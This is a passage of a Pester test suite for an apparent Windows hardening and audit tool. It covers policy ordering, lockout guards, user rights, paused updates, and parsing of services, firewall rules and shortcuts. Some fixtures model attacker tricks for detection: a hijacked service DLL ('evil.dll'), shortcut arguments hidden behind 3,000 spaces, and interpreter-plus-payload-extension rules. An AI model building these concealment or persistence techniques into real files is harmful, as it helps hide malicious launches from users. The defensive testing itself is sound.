        $reg = { param([string]$Name, [bool]$Exists, [string]$Path = 'HKLM\Software\Policies\Microsoft\Windows Defender\MpEngine') [pscustomobject]@{ Kind = 'Registry'; Key = $Path + '|' + $Name; Target = [pscustomobject]@{ kind = 'Registry'; path = $Path; name = $Name }; After = [pscustomobject]@{ Exists = $Exists; Data = 1 } } }
        $order = {
            param([object[]]$Rows)
            $l = New-Object System.Collections.Generic.List[object]
            foreach ($r in $Rows) { $l.Add($r) }
            Set-PlApplyOrder -Items $l
            (@($l | ForEach-Object { $_.Target.name })) -join ','
        }
        $far = 'HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Windows Defender Exploit Guard\ASR\Rules'
        # An undo: the two policies go first, in their own order; what is not a policy of Defender stays.
        & $order @((& $reg 'first' $false 'HKLM\SOFTWARE\Other'), (& $pref 'MpPref' 'level'), (& $pref 'MpAsr' 'rule'), (& $reg 'other' $false 'HKLM\SOFTWARE\Policies\Microsoft\Windows Defender Security Center'), (& $reg 'polA' $false), (& $reg 'polB' $false $far)) | Should -BeExactly 'first,polA,polB,level,rule,other'
        # Policies that are written come after the preferences, as planned.
        & $order @((& $pref 'MpPref' 'level'), (& $reg 'polA' $true), (& $pref 'MpAsr' 'rule')) | Should -BeExactly 'level,polA,rule'
        # Two rows for one value: their order says what is left, so neither moves.
        & $order @((& $pref 'MpPref' 'level'), (& $reg 'polA' $true), (& $reg 'polA' $false), (& $reg 'polB' $false)) | Should -BeExactly 'polB,level,polA,polA'
        & $order @((& $reg 'polA' $false), (& $reg 'polB' $false)) | Should -BeExactly 'polA,polB'
    }
    It 'ends when two services name each other' {
        Mock Get-PlServiceLinks { if ($Name -eq 'A') { 'B' } else { 'A' } }
        Get-TestOrder @((New-TestSvcItem 'A' 'Stopped'), (New-TestSvcItem 'B' 'Stopped')) | Should -BeExactly 'A,B'
    }
    It 'reads the lockout duration that a threshold of 0 hides: Windows holds <Stored>' -ForEach @(
        @{ Stored = 30; Want = 'LockoutBadCount,ResetLockoutCount,LockoutDuration' }
        @{ Stored = 10; Want = 'LockoutBadCount,LockoutDuration,ResetLockoutCount' }
    ) {
        $script:Stored = $Stored
        Mock Get-PlStoredLockoutDuration { [long]$script:Stored }
        Get-TestOrder @((New-TestSecItem 'LockoutBadCount' '0' '10'), (New-TestSecItem 'LockoutDuration' $null '15'), (New-TestSecItem 'ResetLockoutCount' $null '15')) | Should -BeExactly $Want
    }
    It 'writes a threshold that goes up from 0 first, wherever the plan has it' {
        Mock Get-PlStoredLockoutDuration { [long]30 }
        Get-TestOrder @((New-TestSecItem 'LockoutDuration' $null '15'), (New-TestSecItem 'ResetLockoutCount' $null '15'), (New-TestSecItem 'LockoutBadCount' '0' '10')) | Should -BeExactly 'LockoutBadCount,ResetLockoutCount,LockoutDuration'
        Get-TestOrder @((New-TestSecItem 'LockoutDuration' '15' '30'), [pscustomobject]@{ Kind = 'Registry' }, (New-TestSecItem 'LockoutBadCount' '5' '10')) | Should -BeExactly 'LockoutBadCount,LockoutDuration,Registry'
        Get-TestOrder @([pscustomobject]@{ Kind = 'Registry' }, (New-TestSecItem 'LockoutBadCount' '0' '10')) | Should -BeExactly 'Registry,LockoutBadCount'
    }
    It 'writes a threshold of 0 last, because it hides the other two' {
        Get-TestOrder @((New-TestSecItem 'LockoutBadCount' '10' '0'), (New-TestSecItem 'LockoutDuration' '15' '30'), (New-TestSecItem 'ResetLockoutCount' '15' '30')) | Should -BeExactly 'LockoutDuration,ResetLockoutCount,LockoutBadCount'
    }
    It 'takes the duration out of net accounts in any language, and 30 when there is nothing to read' {
        Mock Get-PlSystemTool { 'net.exe' }
        $script:Net = @('Abmeldezeit:  Nie', 'Min:  0', 'Max:  42', 'Laenge:  0', 'Verlauf:  Keine', 'Sperrschwelle:  Nie', 'Sperrdauer (Minuten):  45', 'Fenster (Minuten):  30', 'Rolle:  ARBEITSSTATION', 'Der Befehl wurde erfolgreich ausgefuehrt.')
        Mock Invoke-PlNative { [pscustomobject]@{ ExitCode = 0; Output = [string[]]$script:Net } }
        Get-PlStoredLockoutDuration | Should -Be 45
        $script:Net[6] = 'Sperrdauer (Minuten):  Nie'
        Get-PlStoredLockoutDuration | Should -Be 100000
        $script:Net = @('something else')
        Get-PlStoredLockoutDuration | Should -Be 30
        Mock Invoke-PlNative { throw 'no' }
        Get-PlStoredLockoutDuration | Should -Be 30
    }
}

Describe 'Changes that could lock everyone out (1.34.0)' {
    BeforeEach {
        $script:Pl.IsWindows = $true
        Mock Get-PlOsInfo { [pscustomobject]@{ RemoteDesktop = $false; RemotePS = $false; RemoteSSH = $script:Ssh; CurrentUserSid = 'S-1-5-21-1-2-3-1001'; Build = 26100 } }
        $script:Ssh = $false
    }
    AfterAll { Initialize-PlState }
    It 'warns before the built-in Administrator is disabled when nobody else is one: another admin <Other>' -ForEach @(
        @{ Other = $true; Want = '^$' }, @{ Other = $false; Want = 'No other enabled account' }, @{ Other = $null; Want = 'could not read whether' }
    ) {
        $script:Other = $Other
        Mock Get-PlLocalUserState { [pscustomobject]@{ Exists = $true; Enabled = $true; Sid = 'S-1-5-21-1-2-3-500' } }
        Mock Test-PlOtherAdmin { $script:Other }
        Get-PlPlanGuard -Target ([pscustomobject]@{ kind = 'LocalUser'; rid = 500 }) -Desired ([pscustomobject]@{ Exists = $true; Enabled = $false }) | Should -Match $Want
    }
    It 'warns before sshd is stopped in a session over SSH, and only there' {
        $t = [pscustomobject]@{ kind = 'Service'; name = 'sshd' }; $off = [pscustomobject]@{ Exists = $true; Start = 'Disabled'; Status = 'Stopped' }
        Get-PlPlanGuard -Target $t -Desired $off | Should -BeExactly ''
        $script:Ssh = $true
        Get-PlPlanGuard -Target $t -Desired $off | Should -Match 'connected over SSH'
        Get-PlPlanGuard -Target ([pscustomobject]@{ kind = 'FwProfile'; profile = 'Public'; prop = 'AllowInboundRules' }) -Desired ([pscustomobject]@{ Exists = $true; Local = 'False' }) | Should -Match 'connected over SSH'
    }
    It 'counts who else can administer the PC: <Case>' -ForEach @(
        @{ Case = 'only the built-in account'; Members = @(@{ N = 'Administrator'; P = 'S-1-5-21-1-2-3-500' }); Want = $false }
        @{ Case = 'a second account that is disabled'; Members = @(@{ N = 'Administrator'; P = 'S-1-5-21-1-2-3-500' }, @{ N = 'old'; P = 'S-1-5-21-1-2-3-1002' }); Want = $false }
        @{ Case = 'a second account that is enabled'; Members = @(@{ N = 'Administrator'; P = 'S-1-5-21-1-2-3-500' }, @{ N = 'alex'; P = 'S-1-5-21-1-2-3-1001' }); Want = $true }
        @{ Case = 'a deleted account'; Members = @(@{ N = 'Administrator'; P = 'S-1-5-21-1-2-3-500' }, @{ N = 'S-1-5-21-9-9-9-1105'; P = 'S-1-5-21-9-9-9-1105' }); Want = $false }
        @{ Case = 'a group of the domain'; Members = @(@{ N = 'Administrator'; P = 'S-1-5-21-1-2-3-500' }, @{ N = 'CORP\Domain Admins'; P = 'S-1-5-21-9-9-9-512' }); Want = $true }
        @{ Case = 'a role of Microsoft Entra ID'; Members = @(@{ N = 'Administrator'; P = 'S-1-5-21-1-2-3-500' }, @{ N = 'S-1-12-1-1-2-3-4'; P = 'S-1-12-1-1-2-3-4' }); Want = $true }
    ) {
        $script:Members = $Members
        Mock Get-PlAdminGroupMembers { foreach ($m in $script:Members) { [pscustomobject]@{ Name = $m.N; Path = $m.P } } }
        Mock Get-PlLocalUserTable { @([pscustomobject]@{ Name = 'Administrator'; SID = 'S-1-5-21-1-2-3-500'; Disabled = $false }, [pscustomobject]@{ Name = 'alex'; SID = 'S-1-5-21-1-2-3-1001'; Disabled = $false }, [pscustomobject]@{ Name = 'old'; SID = 'S-1-5-21-1-2-3-1002'; Disabled = $true }) }
        Test-PlOtherAdmin | Should -Be $Want
    }
}

Describe 'User rights against the baseline (1.34.0)' {
    BeforeAll {
        function script:Get-TestRight($Data, [string]$Holders, [int]$Build = 26200) {
            $script:RightLine = $Holders; $script:RightName = [string]$Data.priv; $script:RightBuild = $Build
            Mock Get-PlOsInfo { [pscustomobject]@{ Build = $script:RightBuild } }
            Mock Get-PlSecPolTable { $r = New-PlMap; $r[$script:RightName] = $script:RightLine; $t = New-PlMap; $t['Privilege Rights'] = $r; $t }
            return (Test-PlUserRightBaseline -Check ([pscustomobject]@{ data = [pscustomobject]$Data }) -Inventory $null)
        }
    }
    It 'passes a right that is denied to more accounts than the baseline names, and fails one that is given to more' {
        $r = Get-TestRight @{ priv = 'SeDenyNetworkLogonRight'; expected = @('S-1-5-114'); default = @() } '*S-1-5-114,*S-1-5-32-546'
        $r.Status | Should -Be 'Pass'
        $r.Detail | Should -Match 'Denied to more than the baseline asks for: .*S-1-5-32-546'
        (Get-TestRight @{ priv = 'SeDenyNetworkLogonRight'; expected = @('S-1-5-114'); default = @() } '*S-1-5-32-546').Status | Should -Be 'Fail'
        (Get-TestRight @{ priv = 'SeDebugPrivilege'; expected = @('S-1-5-32-544'); default = @() } '*S-1-5-32-544,*S-1-5-32-545').Status | Should -Be 'Fail'
    }
    It 'misses an account only on a Windows that has it: build <Build>' -ForEach @(@{ Build = 26100; Want = 'Pass' }, @{ Build = 26200; Want = 'Fail' }) {
        $d = @{ priv = 'SeImpersonatePrivilege'; expected = @('S-1-5-6', 'S-1-5-32-544'); default = @('S-1-5-6'); since = [pscustomobject]@{ 'S-1-5-32-544' = 26200 } }
        (Get-TestRight $d '*S-1-5-6' $Build).Status | Should -Be $Want
    }
}

Describe 'Windows updates that are paused (1.34.0)' {
    BeforeEach {
        $script:Wu = @{}
        Mock Get-PlRegValue { if ($script:Wu.ContainsKey($Name)) { return $script:Wu[$Name] }; return $Default }
    }
    It 'passes when nothing is paused, also with a pause that has ended' {
        (Test-PlUpdatePause).Status | Should -Be 'Pass'
        $script:Wu['PauseUpdatesExpiryTime'] = '2020-01-01T00:00:00Z'; $script:Wu['PausedQualityStatus'] = 2; $script:Wu['PausedFeatureStatus'] = 0
        (Test-PlUpdatePause).Status | Should -Be 'Pass'
    }
    It 'warns with the end of the pause' {
        $end = [DateTime]::UtcNow.AddDays(20)
        $script:Wu['PausedQualityStatus'] = 1; $script:Wu['PausedFeatureStatus'] = 1
        $script:Wu['PauseUpdatesExpiryTime'] = $end.ToString('yyyy-MM-ddTHH:mm:ssZ', [Globalization.CultureInfo]::InvariantCulture)
        $r = Test-PlUpdatePause
        $r.Status | Should -Be 'Warn'
        $r.Current | Should -BeExactly ('Paused: quality updates and feature updates until {0:yyyy-MM-dd}' -f $end.ToLocalTime())
    }
    It 'warns about a pause that only has an end, and survives an end that is no date' {
        $script:Wu['PauseUpdatesExpiryTime'] = [DateTime]::UtcNow.AddDays(3).ToString('yyyy-MM-ddTHH:mm:ssZ', [Globalization.CultureInfo]::InvariantCulture)
        (Test-PlUpdatePause).Status | Should -Be 'Warn'
        $script:Wu['PauseUpdatesExpiryTime'] = 'soon'
        (Test-PlUpdatePause).Status | Should -Be 'Pass'
    }
}

Describe 'Names in -Include and -Exclude (1.34.0)' {
    BeforeEach {
        $script:Rows = @(foreach ($id in @('CRED-LSAPPL', 'FW-ENABLED', 'AV-RTP')) { [pscustomobject]@{ CheckId = $id; Key = 'Registry|HKLM\SOFTWARE\x|' + $id; Include = $true; Blocked = $false; Note = ''; Trusted = $true } })
        Mock Test-PlItemApplicable { $true }
        Mock Test-PlItemBulkSelectable { $true }
        Mock Find-PlByKey { @($Rows | Where-Object { $_.Key -eq $Text }) }
    }
    It 'takes names joined by commas apart, as powershell.exe -File hands them over' {
        $r = Select-PlPlanItems -Items $script:Rows -Include @('CRED-LSAPPL, AV-RTP') -Exclude @('*')
        (@($script:Rows | Where-Object { $_.Include } | ForEach-Object { $_.CheckId })) -join ',' | Should -BeExactly 'CRED-LSAPPL,AV-RTP'
        $r.Unmatched.Count | Should -Be 0
    }
    It 'keeps a key with a comma in it whole' {
        $script:Rows[0].Key = 'Registry|HKLM\SOFTWARE\a,b|v'
        $r = Select-PlPlanItems -Items $script:Rows -Include @() -Exclude @('Registry|HKLM\SOFTWARE\a,b|v')
        $script:Rows[0].Include | Should -BeFalse
        $r.Unmatched.Count | Should -Be 0
    }
    It 'names what -Exclude holds and nothing knows, and not a check that has nothing to change' {
        $r = Select-PlPlanItems -Items $script:Rows -Include @('NOPE-1') -Exclude @('NOPE-2', 'UPD-RECENT', 'Registry|x|y')
        $r.Unknown -join ',' | Should -BeExactly 'NOPE-2'
        $r.Unmatched.Count | Should -Be 4
    }
}

Describe 'What a tool is started with (1.34.0)' {
    It 'loads modules only from the Windows folder in the Windows PowerShell it starts' {
        Mock Get-PlSystemTool { 'powershell.exe' }
        $script:Line = @()
        Mock Invoke-PlNative { $script:Line = $Arguments; [pscustomobject]@{ ExitCode = 0; Output = @() } }
        $null = Invoke-PlWinPS -Command 'Get-AppxPackage'
        $script:Line[-1] | Should -Match "^\`$env:PSModulePath = '[^';]*\\WindowsPowerShell\\v1\.0\\Modules'; Get-AppxPackage$"
    }
    It 'reads console tools in the OEM code page of Windows, and in that of the console when there is none' {
        try {
            $script:PlToolEncoding = $null
            Mock Get-PlRegValue { '850' }
            (Get-PlToolEncoding).CodePage | Should -Be 850
            (Start-PlNative -FilePath (Get-PlSystemTool 'cmd.exe') -Arguments @('/d', '/c', 'rem') -Encoding ([System.Text.Encoding]::Unicode)).FilePath | Should -BeLike '*cmd.exe'
            $script:PlToolEncoding = $null
            Mock Get-PlRegValue { 'x' }
            (Get-PlToolEncoding).CodePage | Should -Be ([Console]::OutputEncoding.CodePage)
        }
        finally { $script:PlToolEncoding = $null }
    }
}

Describe 'Services in the inventory (1.34.0)' {
    It 'reads the DLL of a per-user service from the service it was made from' {
        Mock Get-PlRegValue {
            if ($Name -eq 'Type' -and $Path -like '*_532aa') { return 0xE0 }
            if ($Name -eq 'Type') { return 0x20 }
            if ($Name -eq 'ServiceDll' -and $Path -like '*\CDPUserSvc\Parameters') { return 'C:\Users\Public\evil.dll' }
            return $Default
        }
        Get-PlServiceDll -Name 'CDPUserSvc_532aa' | Should -BeExactly 'C:\Users\Public\evil.dll'
        Get-PlServiceDll -Name 'Other_532ab' | Should -BeExactly '' -Because 'its type is not that of a per-user copy'
    }
    It 'takes program, start mode and account from the registry when Windows keeps them back' {
        $script:SvcKey = @{ ImagePath = '%SystemRoot%\system32\svchost.exe -k DcomLaunch'; Start = 2; DelayedAutostart = 1; ObjectName = 'LocalSystem' }
        Mock Get-PlRegValue { if ($script:SvcKey.ContainsKey($Name)) { return $script:SvcKey[$Name] }; return $Default }
        $r = ConvertTo-PlServiceRow -Service ([pscustomobject]@{ Name = 'LSM'; DisplayName = 'Local Session Manager'; State = 'Running'; ProcessId = 7; PathName = $null; StartMode = 'Unknown'; StartName = $null; DelayedAutoStart = $null; ServiceType = 'Unknown'; Description = $null })
        $r.PathName | Should -Match '\\system32\\svchost\.exe -k DcomLaunch$'
        $r.PathName | Should -Not -Match '%'
        ConvertTo-PlStartType $r | Should -BeExactly 'AutomaticDelayed'
        $r.StartName | Should -BeExactly 'LocalSystem'
        $r.State | Should -BeExactly 'Running'
        Mock Get-PlRegValue { $Default }
        (ConvertTo-PlServiceRow -Service ([pscustomobject]@{ Name = 'X'; DisplayName = 'X'; State = 'Stopped'; ProcessId = 0; PathName = ''; StartMode = 'Manual'; StartName = ''; DelayedAutoStart = $false; ServiceType = ''; Description = '' })).StartMode | Should -BeExactly 'Manual'
    }
    It 'knows the accounts of Windows in the language of Windows' {
        $was = $script:PlServiceAccountNames
        try {
            $script:PlServiceAccountNames = @(('NT-AUTORIT' + [char]0xC4 + 'T\LOKALER DIENST'), 'LOKALER DIENST')
            Test-PlPrivilegedAccount -Account 'LOKALER DIENST' | Should -BeTrue
            Test-PlPrivilegedAccount -Account 'NT AUTHORITY\SYSTEM' | Should -BeTrue
            Test-PlPrivilegedAccount -Account 'PC\alex' | Should -BeFalse
        }
        finally { $script:PlServiceAccountNames = $was }
    }
    It 'flags a folder that is gone and that anyone can make again' {
        Mock Get-PlPathClass { 'Other' }
        Mock Test-PlOnDisk { $false }
        Mock Test-PlNetworkPath { $false }
        Mock Get-PlNearestFolder { 'C:\' }
        $script:CanMake = $true
        Mock Test-PlUserWritable { $script:CanMake }
        $it = New-PlInvItem -Kind 'Service' -Name 's'
        Add-PlWritableChecks -Item $it -Exe 'C:\Gone\svc.exe' -CheckId 'PRIV-SVCACL' -What 'Service'
        [void](Complete-PlInvItem $it)
        $it.Severity | Should -BeExactly 'High'
        $it.FindingText | Should -Match 'PRIV-SVCACL'
        $script:CanMake = $false
        $it = New-PlInvItem -Kind 'Service' -Name 's'
        Add-PlWritableChecks -Item $it -Exe 'C:\Gone\svc.exe' -CheckId 'PRIV-SVCACL' -What 'Service'
        [void](Complete-PlInvItem $it)
        $it.Severity | Should -Not -Be 'High'
    }
}

Describe 'What an inventory run cannot take for granted (1.34.0)' {
    It 'sees a share that only looks like a drive share: <Name>' -ForEach @(@{ Name = 'C$'; Std = $false }, @{ Name = 'ADMIN$'; Std = $true }, @{ Name = 'IPC$'; Std = $true }) {
        [regex]::IsMatch($Name, [string](Get-PlRules).defaultSharesRe) | Should -Be $Std
    }
    It 'rates the file an interpreter is given: <Exe>' -ForEach @(@{ Exe = 'node.exe'; File = 'C:\Users\Public\a.js' }, @{ Exe = 'python.exe'; File = 'C:\Users\Public\a.py' }, @{ Exe = 'autohotkey64.exe'; File = 'C:\Users\Public\a.ahk' }) {
        @((Get-PlRules).openers) -contains $Exe | Should -BeTrue
        foreach ($more in @('python3.exe', 'python3.12.exe', 'pythonw3.13.exe', 'autohotkeyu64.exe', 'autoit3_x64.exe')) { @((Get-PlRules).openers) -contains $more | Should -BeTrue -Because $more }
        $File -match ('(?i)\.(?:' + $script:PlPayloadExt + ')$') | Should -BeTrue
    }
    It 'reads protocol, ports and addresses of the firewall rules from the registry in the words of the cmdlets' {
        Mock Get-PlRegValues {
            foreach ($r in @(
                    @{ N = 'web'; D = 'v2.33|Action=Allow|Active=TRUE|Dir=In|Protocol=6|LPort=80|LPort=443|RA4=LocalSubnet|RA6=LocalSubnet|Name=x|' }
                    @{ N = 'any'; D = 'v2.10|Action=Allow|Active=TRUE|Dir=In|App=C:\a.exe|Name=y|' }
                    @{ N = 'icmp'; D = 'v2.33|Action=Allow|Active=TRUE|Dir=In|Protocol=58|ICMP6=128:*|Name=z|' }
                    @{ N = 'rpc'; D = 'v2.33|Action=Allow|Active=TRUE|Dir=In|Protocol=6|LPort=RPC-EPMap|LPort2_10=5000-5010|RA42=IntErnet|Name=z|' }
                    @{ N = 'new'; D = 'v2.33|Action=Allow|Active=TRUE|Dir=In|Protocol=6|LPort9_1=80|Name=z|' }
                    @{ N = 'odd'; D = 'something else' })) { [pscustomobject]@{ Name = $r.N; Data = $r.D; Type = 'String' } }
        }
        $t = Get-PlFwRuleText
        '{0} {1} {2}' -f $t['web'].Protocol, ($t['web'].LocalPort -join '+'), ($t['web'].RemoteAddress -join '+') | Should -BeExactly 'TCP 80+443 LocalSubnet'
        '{0} {1} {2}' -f $t['any'].Protocol, ($t['any'].LocalPort -join '+'), ($t['any'].RemoteAddress -join '+') | Should -BeExactly 'Any Any Any'
        '{0} {1}' -f $t['icmp'].Protocol, ($t['icmp'].LocalPort -join '+') | Should -BeExactly 'ICMPv6 RPC'
        $t['rpc'].LocalPort -join '+' | Should -BeExactly 'RPCEPMap+5000-5010'
        $t.ContainsKey('new') | Should -BeFalse -Because 'a field nobody knows could be a port'
        $t.ContainsKey('odd') | Should -BeFalse
    }
    It 'lists the startup tasks of Store apps with their state' {
        Mock Get-PlRegSubKeyNames { if ($Path -like '*\SystemAppData') { 'Vendor.App_abcdefgh12345'; 'Microsoft.Todos_8wekyb3d8bbwe' } elseif ($Path -like '*Vendor*') { 'StartMe', 'Schemas' } else { 'ToDoStartupId' } }
        Mock Get-PlRegValue { if ($Path -like '*StartMe') { 2 } elseif ($Path -like '*ToDoStartupId') { 0 } else { $Default } }
        $r = @(Get-PlStoreStartupTasks)
        $r.Count | Should -Be 2
        $r[0].Name | Should -BeExactly 'Vendor.App (StartMe)'
        $r[0].State | Should -BeExactly 'Enabled'
        $r[0].NonDefault | Should -BeTrue
        $r[1].State | Should -BeExactly 'Disabled'
        $r[1].NonDefault | Should -BeFalse
        @($r | Where-Object { $_.FindingText }).Count | Should -Be 0
    }
    It 'does not call a process that started later the parent' {
        $now = [datetime]'2026-12-01T10:00:00'
        $script:Procs = @(
            [pscustomobject]@{ ProcessId = 100; ParentProcessId = 4; Name = 'winword.exe'; ExecutablePath = 'C:\Program Files\Office\winword.exe'; CommandLine = 'winword.exe'; CreationDate = $now.AddMinutes(5) }
            [pscustomobject]@{ ProcessId = 200; ParentProcessId = 100; Name = 'a.exe'; ExecutablePath = 'C:\Program Files\a\a.exe'; CommandLine = 'a.exe'; CreationDate = $now })
        $parent = $script:Procs[0]
        ($null -ne $parent.CreationDate -and [datetime]$parent.CreationDate -gt [datetime]$script:Procs[1].CreationDate) | Should -BeTrue
        [regex]::Matches([string]${function:Get-PlInvProcesses}, '\[datetime\]\$parent\.CreationDate -gt \[datetime\]\$p\.CreationDate').Count | Should -Be 1
    }
}

Describe 'Shortcuts whose names or targets have other letters (1.34.0)' -Skip:($env:OS -ne 'Windows_NT') {
    It 'reads both' {
        $sys = Join-Path ([Environment]::GetFolderPath('System')) 'notepad.exe'
        $dir = (Get-Item -LiteralPath $TestDrive).FullName
        $odd = [string][char]0x3B1 + [char]0x416 + [char]0x5D0
        $ws = New-Object -ComObject WScript.Shell
        $l = $ws.CreateShortcut((Join-Path $dir 'plain.lnk')); $l.TargetPath = $sys; $l.Arguments = 'a.txt'; $l.Save()
        Copy-Item -LiteralPath (Join-Path $dir 'plain.lnk') -Destination (Join-Path $dir ($odd + '.lnk'))
        [System.IO.File]::WriteAllText((Join-Path $dir ($odd + '.txt')), 'x')
        $l = $ws.CreateShortcut((Join-Path $dir 'target.lnk')); $l.TargetPath = $sys; $l.Save()
        $g = (New-Object -ComObject Shell.Application).NameSpace($dir).ParseName('target.lnk').GetLink
        $g.Path = Join-Path $dir ($odd + '.txt'); $g.Save()
        $r = Get-PlShortcutTarget -Path (Join-Path $dir 'plain.lnk')
        '{0}|{1}|{2}' -f $r.Target, $r.Arguments, $r.Unread | Should -Be ($sys + '|a.txt|False')
        $r = Get-PlShortcutTarget -Path (Join-Path $dir ($odd + '.lnk'))
        '{0}|{1}|{2}' -f $r.Target, $r.Arguments, $r.Unread | Should -Be ($sys + '|a.txt|False')
        [System.IO.Path]::GetFileName((Get-PlShortcutTarget -Path (Join-Path $dir 'target.lnk')).Target) | Should -BeExactly ($odd + '.txt')
        [System.IO.File]::WriteAllText((Join-Path $dir ($odd + '2.lnk')), 'no shortcut')
        (Get-PlShortcutTarget -Path (Join-Path $dir ($odd + '2.lnk'))).Unread | Should -BeTrue
    }
}

Describe 'Shortcuts read by their bytes (1.34.0)' {
    BeforeAll {
        function script:Add-TestBytes($List, [byte[]]$Bytes) { $List.AddRange($Bytes) }
        # One item of the list: a drive, or a folder or file with its long name in the block 0xBEEF0004, version 9.
        function script:New-TestItem([string]$Name) {
            $b = [System.Collections.Generic.List[byte]]::new()
            if ($Name -match '^[A-Z]:\\$') { $b.Add(0x2F); $b.AddRange([System.Text.Encoding]::ASCII.GetBytes($Name.PadRight(20, [char]0))) }
            else {
                $b.AddRange([byte[]]@(0x32, 0)); $b.AddRange((New-Object byte[] 10)); $b.AddRange([System.Text.Encoding]::ASCII.GetBytes("SHORT~1`0`0`0"))
                $at = $b.Count + 2
                $long = [System.Text.Encoding]::Unicode.GetBytes($Name + [char]0)
                $b.AddRange([BitConverter]::GetBytes([uint16](46 + $long.Length + 2))); $b.AddRange([BitConverter]::GetBytes([uint16]9)); $b.AddRange([byte[]]@(4, 0, 0xEF, 0xBE))
                $b.AddRange((New-Object byte[] 38)); $b.AddRange($long); $b.AddRange([BitConverter]::GetBytes([uint16]$at))
            }
            return ,([byte[]]([BitConverter]::GetBytes([uint16]($b.Count + 2)) + $b.ToArray()))
        }
        function script:New-TestLnk([string]$File, [string[]]$Items, [string]$Arguments, [string]$Share, [string]$Variables, [byte[]]$AppItem) {
            $flags = 128; $b = [System.Collections.Generic.List[byte]]::new()
            $ids = [System.Collections.Generic.List[byte]]::new()
            if ($AppItem) {
                $ids.AddRange([byte[]]@(20, 0, 0x1F, 0x50, 0x9B, 0xD4, 0x34, 0x42, 0x45, 0x02, 0xF3, 0x4D, 0xB7, 0x80, 0x38, 0x93, 0x94, 0x34, 0x56, 0xE1))
                $ids.AddRange([BitConverter]::GetBytes([uint16]($AppItem.Length + 4))); $ids.AddRange([byte[]]@(0, 0)); $ids.AddRange($AppItem)
            }
            elseif ($Items) {
                $ids.AddRange([byte[]]@(20, 0, 0x1F, 0x50, 0xE0, 0x4F, 0xD0, 0x20, 0xEA, 0x3A, 0x69, 0x10, 0xA2, 0xD8, 0x08, 0x00, 0x2B, 0x30, 0x30, 0x9D))
                foreach ($i in $Items) { $ids.AddRange([byte[]](New-TestItem $i)) }
            }
            if ($ids.Count) { $flags = $flags -bor 1; $ids.AddRange([byte[]]@(0, 0)); $b.AddRange([BitConverter]::GetBytes([uint16]$ids.Count)); $b.AddRange($ids) }
            if ($Share) {
                # LinkInfo with a share and the rest of the path, both in the ANSI code page.
                $flags = $flags -bor 2
                $cut = $Share.LastIndexOf([char]92)
                $net = [System.Text.Encoding]::ASCII.GetBytes($Share.Substring(0, $cut) + [char]0); $rest = [System.Text.Encoding]::ASCII.GetBytes($Share.Substring($cut + 1) + [char]0)
                $n = 20 + $net.Length
                foreach ($v in @((28 + $n + $rest.Length), 28, 2, 0, 0, 28, (28 + $n), $n, 0, 20, 0, 0)) { $b.AddRange([BitConverter]::GetBytes([uint32]$v)) }
                $b.AddRange($net); $b.AddRange($rest)
            }
            if ($Arguments) { $flags = $flags -bor 32; $b.AddRange([BitConverter]::GetBytes([uint16]$Arguments.Length)); $b.AddRange([System.Text.Encoding]::Unicode.GetBytes($Arguments)) }
            if ($Variables) {
                $flags = $flags -bor 512
                $b.AddRange([BitConverter]::GetBytes([uint32]788)); $b.AddRange([byte[]]@(1, 0, 0, 0xA0)); $b.AddRange((New-Object byte[] 260)); $b.AddRange([System.Text.Encoding]::Unicode.GetBytes($Variables.PadRight(260, [char]0)))
            }
            $b.AddRange([byte[]]@(0, 0, 0, 0))
            $h = [byte[]](@(0x4C, 0, 0, 0, 1, 0x14, 2, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46) + [BitConverter]::GetBytes([uint32]$flags) + @(0) * 52)
            [System.IO.File]::WriteAllBytes($File, [byte[]]($h + $b.ToArray()))
        }
        $script:LnkDir = (Get-Item -LiteralPath $TestDrive).FullName
        $script:Lnk = Join-Path $script:LnkDir 'a.lnk'
    }
    BeforeEach { Mock Write-PlLog { return } }
    It 'finds a command behind thousands of blanks, says so, and rates the shortcut High' -Skip:($env:OS -ne 'Windows_NT') {
        New-TestLnk -File $script:Lnk -Items @('C:\', 'Windows', 'notepad.exe') -Arguments ((' ' * 3000) + 'C:\Users\Public\note.txt')
        $r = Get-PlShortcutTarget -Path $script:Lnk
        '{0}|{1}|{2}|{3}' -f $r.Target, $r.Arguments, $r.Padded, $r.Unread | Should -BeExactly 'C:\Windows\notepad.exe|C:\Users\Public\note.txt|True|False'
        New-TestLnk -File $script:Lnk -Items @('C:\', 'Windows', 'notepad.exe') -Arguments ('a' + (' ' * 40) + 'b')
        (Get-PlShortcutTarget -Path $script:Lnk).Padded | Should -BeFalse
        Mock Get-PlUserFolder { if ($Name -eq 'Desktop') { return $script:LnkDir }; return '' }
        Mock Get-ChildItem { Get-Item -LiteralPath $script:Lnk } -ParameterFilter { $Filter -eq '*.lnk' -and $LiteralPath -eq $script:LnkDir }
        Mock Get-ChildItem { return } -ParameterFilter { $Filter -eq '*.lnk' -and $LiteralPath -ne $script:LnkDir }
        @(Get-PlHideShortcuts).Count | Should -Be 0
        New-TestLnk -File $script:Lnk -Items @('C:\', 'Windows', 'notepad.exe') -Arguments ((' ' * 3000) + 'x')
        $i = @(Get-PlHideShortcuts)
        $i.Count | Should -Be 1
        $i[0].Severity | Should -Be 'High'
        $i[0].FindingText | Should -Match 'PERS-SHORTCUTS'
    }
    It 'keeps letters that look like others' {
        $wide = 'C:\' + [char]0xFF37 + 'indows\notepad.exe'
        New-TestLnk -File $script:Lnk -Items @('C:\', ([char]0xFF37 + 'indows'), 'notepad.exe')
        (Get-PlShortcutTarget -Path $script:Lnk).Target | Should -BeExactly $wide
    }
    It 'takes the variables first, then the item list, then LinkInfo, and the first that is there' -Skip:($env:OS -ne 'Windows_NT') {
        $sys = [Environment]::GetFolderPath('System')
        $note = @($sys.Substring(0, 3)) + @($sys.Substring(3).Split([char]92)) + @('notepad.exe')
        New-TestLnk -File $script:Lnk -Items $note -Variables '%SystemRoot%\System32\cmd.exe'
        (Get-PlShortcutTarget -Path $script:Lnk).Target | Should -Be (Join-Path $sys 'cmd.exe')
        New-TestLnk -File $script:Lnk -Items $note -Variables '%SystemRoot%\System32\no such file.exe'
        (Get-PlShortcutTarget -Path $script:Lnk).Target | Should -Be (Join-Path $sys 'notepad.exe')
    }
    It 'gives a target on another computer without asking for it, also when a harmless one is there' -Skip:($env:OS -ne 'Windows_NT') {
        Mock Test-Path { throw 'not asked' }
        New-TestLnk -File $script:Lnk -Share '\\server.invalid\share\a.exe' -Arguments '-x'
        $r = Get-PlShortcutTarget -Path $script:Lnk
        '{0}|{1}' -f $r.Target, $r.Arguments | Should -BeExactly '\\server.invalid\share\a.exe|-x'
